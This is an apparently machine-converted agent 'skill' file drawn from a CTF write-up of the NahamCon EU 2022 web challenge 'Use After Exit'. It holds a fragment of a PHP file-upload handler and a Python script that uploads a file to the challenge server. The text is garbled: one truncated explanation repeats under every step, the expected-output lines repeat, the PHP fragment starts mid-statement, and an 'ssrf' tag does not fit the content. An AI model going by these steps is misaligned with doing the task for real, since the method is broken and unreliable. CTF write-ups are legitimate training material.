---
id: challenge-use-after-exit-29a74d
name: Use After Exit
description: Overall difficulty for me (From 1-10 stars): ★★★★★★★★★★ Challenge difficulty: Medium
category: web
triggers: [use after exit, ssrf, nahamcon eu ctf 2022, exit]
tools: [curl, wget, python, file]
artifacts: [.jpg]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-d3dc2bce815a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Use After Exit

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-d3dc2bce815a.json` (`TECH-793FF304A3FACF22`)
**Source validation:** `imported`

## When to use

- Use After Exit
- ssrf
- NahamCon EU CTF 2022

## Steps

### 1. Find The Flag

Home page: Hmm... Let's break down that PHP code: error_reporting(0);, means turn off all error reporting If POST request parameter submit is set, do: file_name = URL decode the file name tmp_path = The full path of temporary file of the uploaded file If the file_name does NOT contain .jpg, then echos out Invalid file name and exit with an error code content = The content of the uploaded file all_content = Add handle = Open file_name in write mode Then write all_content in the handle, close the

```bash
';
    $handle = fopen($file_name, "w");
    fwrite($handle, $all_content);
    fclose($handle);
    echo "Done.";
}
else{
    show_source(__FILE__);
}
?>
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done.

### 2. Find The Flag (command 2)

Home page: Hmm... Let's break down that PHP code: error_reporting(0);, means turn off all error reporting If POST request parameter submit is set, do: file_name = URL decode the file name tmp_path = The full path of temporary file of the uploaded file If the file_name does NOT contain .jpg, then echos out Invalid file name and exit with an error code content = The content of the uploaded file all_content = Add handle = Open file_name in write mode Then write all_content in the handle, close the

```python
#!/usr/bin/python3

import requests

url = 'http://challenge.nahamcon.com:30714/'

data = {
	'submit': 'submit'
}

file = {
	'file': open('./FILE_HERE', 'rb')
}

print(requests.post(url, data=data, files=file).text)
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done.

### 3. Find The Flag (command 3)

Home page: Hmm... Let's break down that PHP code: error_reporting(0);, means turn off all error reporting If POST request parameter submit is set, do: file_name = URL decode the file name tmp_path = The full path of temporary file of the uploaded file If the file_name does NOT contain .jpg, then echos out Invalid file name and exit with an error code content = The content of the uploaded file all_content = Add handle = Open file_name in write mode Then write all_content in the handle, close the

```python
file = {
	'file': open('./test.jpg', 'rb')
}
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done. ... ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Use-After-Exit] └─# python3 exploit.py Done.

## Placeholders to review

`FILE_HERE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
